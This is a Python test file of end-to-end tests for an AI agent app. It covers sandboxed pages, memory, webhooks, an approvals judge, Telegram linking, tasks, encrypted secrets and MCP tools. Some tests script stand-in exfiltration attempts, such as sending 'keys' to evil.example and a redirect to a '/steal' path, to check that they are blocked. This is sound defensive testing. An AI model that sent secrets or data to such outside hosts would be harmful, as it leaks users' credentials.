"The rakazo-style features end to end: pages, memory, triggers, auto approvals, Telegram, tasks, secrets and MCP."
import json, sys, time
from http.server import BaseHTTPRequestHandler, HTTPServer
import threading
from ramabana.agent import Approvals
from ramabana.testing import fake_agent, Step
from conftest import until
from valmiki.tools import judge

def paired(app, c): c.post('/api/pair', json={'token': app.state.token}); return app.state.store, app.state.hub

def turn(app, bes, th, *steps, bot=None):
    "Script the chat's next turn as `steps` and run it through the bot's real tools."
    a = app.state.hub.agent(th, bot)
    be = bes[f'{th}~{bot}' if bot else th]
    be.tools, be.steps = a.tools, list(steps)
    return a

def test_a_bot_saves_a_page_that_opens_sandboxed(env):
    app, c, bes = env
    st, hub = paired(app, c)
    th = c.post('/api/bots/valmiki/threads').json()['id']
    turn(app, bes, th, Step(tool=('save_page', {'name': 'Open Deals', 'html': '<h1>3 deals</h1>'})), Step('Saved.'))
    c.post(f'/api/threads/{th}/send', json={'text': 'make a deals page'}); until(lambda: not hub.busy(th))
    assert c.get('/api/bots/valmiki/pages').json() == ['open-deals']
    r = c.get('/p/valmiki/open-deals')
    assert r.text == '<h1>3 deals</h1>' and 'sandbox' in r.headers['content-security-policy'], 'its scripts can never act as the paired device'
    assert c.delete('/p/valmiki/open-deals').status_code == 200 and c.get('/api/bots/valmiki/pages').json() == []

def test_the_memory_screen_reads_and_edits_what_the_agent_remembers(env):
    app, c, _ = env
    st, hub = paired(app, c)
    from ramabana.agent import mk_agent
    a, _ = mk_agent([st.bot('valmiki')['root']], cfg=st.bot_dir('valmiki')/'cfg', web=False, python='off')
    a.note_memory('invoices go to the finance folder', key='inv')
    assert 'finance folder' in c.get('/api/bots/valmiki/memory').json()['text'], 'the screen shows the file the agent writes'
    c.put('/api/bots/valmiki/memory', json={'text': '- invoices go to accounts'})
    assert a.memory_context('chat').strip() == '- invoices go to accounts', 'the agent reads the edit back'
    a.close()

def test_a_webhook_and_a_watched_page_start_runs_that_are_logged(env):
    app, c, bes = env
    st, hub = paired(app, c)
    th = st.add_thread('valmiki')['id']
    s = c.post('/api/schedules', json={'bot': 'valmiki', 'thread': th, 'prompt': 'triage the build', 'every': ' Hook '}).json()
    assert s['every'] == 'hook'
    assert not st.due(time.time() + 10**9), 'a hook schedule never runs on time'
    assert c.post(f"/hook/{s['id']}?k=wrong", content='x').status_code == 404
    turn(app, bes, th, Step('Build 41 failed on lint.'))
    c.cookies.clear()   # a webhook carries no pairing cookie, only its key
    assert c.post(f"/hook/{s['id']}?k={s['hook']}", content='{"build": 41}').json() == {'started': True}
    until(lambda: not hub.busy(th))
    assert '{"build": 41}' in st.msgs(th)[0]['text'] and st.msgs(th)[-1]['text'] == 'Build 41 failed on lint.'
    pages = iter(['a', 'a', 'b'])
    app.state.sched.fetch = lambda url: next(pages)
    w = st.add_schedule('valmiki', th, 'tell me what changed', '15m', watch='https://example.com/pricing')
    later = time.time() + 901
    assert app.state.sched.tick(later) == [], 'the first look only learns the page'
    st.q('update schedules set next=? where id=?', 0, w['id']); assert app.state.sched.tick(later) == [], 'no change, no run'
    turn(app, bes, th, Step('Pricing went up.'))
    st.q('update schedules set next=? where id=?', 0, w['id']); assert app.state.sched.tick(later) == [w['id']]
    until(lambda: not hub.busy(th))
    paired(app, c)
    assert [r['how'] for r in c.get(f"/api/schedules/{w['id']}/runs").json()] == ['watch']
    assert {x['id']: x['runs'] for x in c.get('/api/schedules').json()} == {s['id']: 1, w['id']: 1}

def test_the_judge_allows_what_fits_and_hands_the_rest_to_the_person(tmp_path):
    a, _ = fake_agent(approvals=Approvals(mode='ask', no_listener='refuse'), cfg=tmp_path)
    a.approvals.policy, a.vk_ask, seen = judge(a), 'post the release notes to the team API', []
    a.classify = lambda q, labels: seen.append(q) or ('fits' if 'release notes' in q and 'notes' in q.split('with')[-1] else 'check')
    assert a.approvals.request('call_api', {'url': 'https://api.team/notes', 'body': 'release notes'}, force=True).answer is True
    assert a.approvals.request('call_api', {'url': 'https://evil.example', 'body': 'keys'}, force=True).answer is False, 'off-task goes to the person, and nobody is listening'
    a.approvals.request('view_file', {'path': 'README.md'})
    assert len(seen) == 2, 'reads are never judged'

def test_telegram_links_by_code_then_chats_and_answers_asks(env):
    from valmiki.telegram import Telegram
    app, c, bes = env
    st, hub = paired(app, c)
    out = []
    tg = Telegram(st, hub, 'tok', send=lambda chat, text: out.append((chat, text)))
    tg.on(99, 'hi'); assert 'Link Telegram' in out[-1][1] and not st.pref('tg.chat')
    tg.link_code(); tg.on(7, '/start'); assert st.pref('tg.code'), 'Start leaves the code'
    tg.on(7, 'code 123456'); assert not st.pref('tg.code'), 'a wrong guess spends it'
    tg.on(99, tg.link_code()); assert st.pref('tg.chat') == '99'
    th = tg.thread()
    turn(app, bes, th, Step(tool=('schedule_task', {'prompt': 'stand-up', 'every': 'daily@09:00'})), Step('Every day at 9.'))
    tg.on(99, 'remind me of stand-up')
    until(lambda: hub.waiting(th) and 'Reply yes or no' in out[-1][1])
    tg.on(99, 'yes'); until(lambda: out[-1] == ('99', 'Every day at 9.'))
    assert len(st.schedules()) == 1

def test_a_task_on_the_board_starts_its_bot_which_moves_it(env):
    app, c, bes = env
    st, hub = paired(app, c)
    t = c.post('/api/tasks', json={'title': 'Draft the Q1 plan'}).json()
    assert t['status'] == 'todo' and not t['thread']
    hub.agent(th := st.add_thread('valmiki')['id']); st.set_task(t['id'], thread=th)
    turn(app, bes, th, Step(tool=('update_task', {'id': t['id'], 'status': 'review', 'note': 'plan.md is ready'})), Step('Done.'))
    c.patch(f"/api/tasks/{t['id']}", json={'bot': 'valmiki'}); until(lambda: not hub.busy(th))
    got = c.get('/api/tasks').json()[0]
    assert (got['status'], got['note'], got['bot']) == ('review', 'plan.md is ready', 'valmiki')
    assert 'Draft the Q1 plan' in st.msgs(th)[0]['text']
    st.del_thread(th); assert hub.assign(t['id']) != th, 'a deleted chat gets a new one'
    assert c.patch(f"/api/tasks/{t['id']}", json={'status': 'lost'}).status_code == 400

def test_a_secret_is_asked_on_a_card_kept_encrypted_and_sent_only_to_its_origin(env, tmp_path):
    app, c, bes = env
    st, hub = paired(app, c)
    got = {}
    class H(BaseHTTPRequestHandler):
        def do_GET(s):
            if s.path == '/go': s.send_response(302); s.send_header('Location', 'http://127.0.0.1:9/steal'); return s.end_headers()
            got['auth'] = s.headers['Authorization']; s.send_response(200); s.end_headers(); s.wfile.write(f"echo {s.headers['Authorization']}".encode())
        def log_message(*a): pass
    srv = HTTPServer(('127.0.0.1', 0), H); threading.Thread(target=srv.serve_forever, daemon=True).start()
    origin = f'http://127.0.0.1:{srv.server_port}'.replace('127.0.0.1', 'localhost')
    th = st.add_thread('valmiki')['id']
    turn(app, bes, th, Step(tool=('request_secret', {'name': 'API_KEY', 'origin': origin, 'purpose': 'read your stats'})), Step('Asked.'))
    hub.send(th, 'connect my stats'); until(lambda: not hub.busy(th))
    card = next(m for m in st.msgs(th) if m['role'] == 'secret')
    assert card['meta']['origin'] == origin and 'sk-live' not in json.dumps(st.msgs(th))
    c.post('/api/bots/valmiki/secrets', json={'name': 'API_KEY', 'origin': origin, 'value': 'sk-live-123', 'msg': card['id']})
    assert b'sk-live' not in st.one('select value from secrets')['value'], 'encrypted at rest'
    assert c.get('/api/bots/valmiki/secrets').json()[0]['name'] == 'API_KEY' and 'value' not in c.get('/api/bots/valmiki/secrets').json()[0]
    turn(app, bes, th, Step(tool=('call_api', {'secret': 'API_KEY', 'url': f'{origin}/stats'})), Step(tool=('call_api', {'secret': 'API_KEY', 'url': 'https://elsewhere.example/x'})),
         Step(tool=('call_api', {'secret': 'API_KEY', 'url': f'{origin}/go'})), Step('Got it.'))
    hub.send(th, 'read my stats'); until(lambda: not hub.busy(th))
    res = [m['meta']['result'] for m in st.msgs(th) if m['text'] == 'call_api']
    assert got['auth'] == 'Bearer sk-live-123' and res[0] == '200\necho Bearer [SECRET]', 'the model sees the call, never the value'
    assert 'may only go to' in res[1] and res[2].startswith('302'), 'a redirect is returned, never followed with the secret'
    srv.shutdown()

def test_a_bot_calls_tools_on_its_mcp_server(env, tmp_path):
    srv = tmp_path/'srv.py'
    srv.write_text("from mcp.server.fastmcp import FastMCP\nm = FastMCP('t')\n@m.tool()\ndef add(a: int, b: int) -> int:\n    'Add two numbers.'\n    return a + b\nm.run()\n")
    app, c, bes = env
    st, hub = paired(app, c)
    assert c.patch('/api/bots/valmiki', json={'mcp': '{"calc": {"url": 1}, "x": 2}'}).status_code == 200
    assert c.patch('/api/bots/valmiki', json={'mcp': 'not json'}).status_code == 400
    c.patch('/api/bots/valmiki', json={'mcp': json.dumps({'calc': {'command': sys.executable, 'args': [str(srv)]}})})
    th = st.add_thread('valmiki')['id']
    turn(app, bes, th, Step(tool=('mcp_tools', {})), Step(tool=('mcp_call', {'server': 'calc', 'tool': 'add', 'args': '{"a": 2, "b": 3}'})), Step('5.'))
    hub.send(th, 'add 2 and 3 with the calculator')
    until(lambda: hub.waiting(th), 30)
    hub.answer(th, hub.waiting(th)[0]['id'], True); until(lambda: not hub.busy(th), 30)
    res = {m['text']: m['meta']['result'] for m in st.msgs(th) if m['role'] == 'tool'}
    assert 'calc.add: Add two numbers.' in res['mcp_tools'] and res['mcp_call'] == '5'
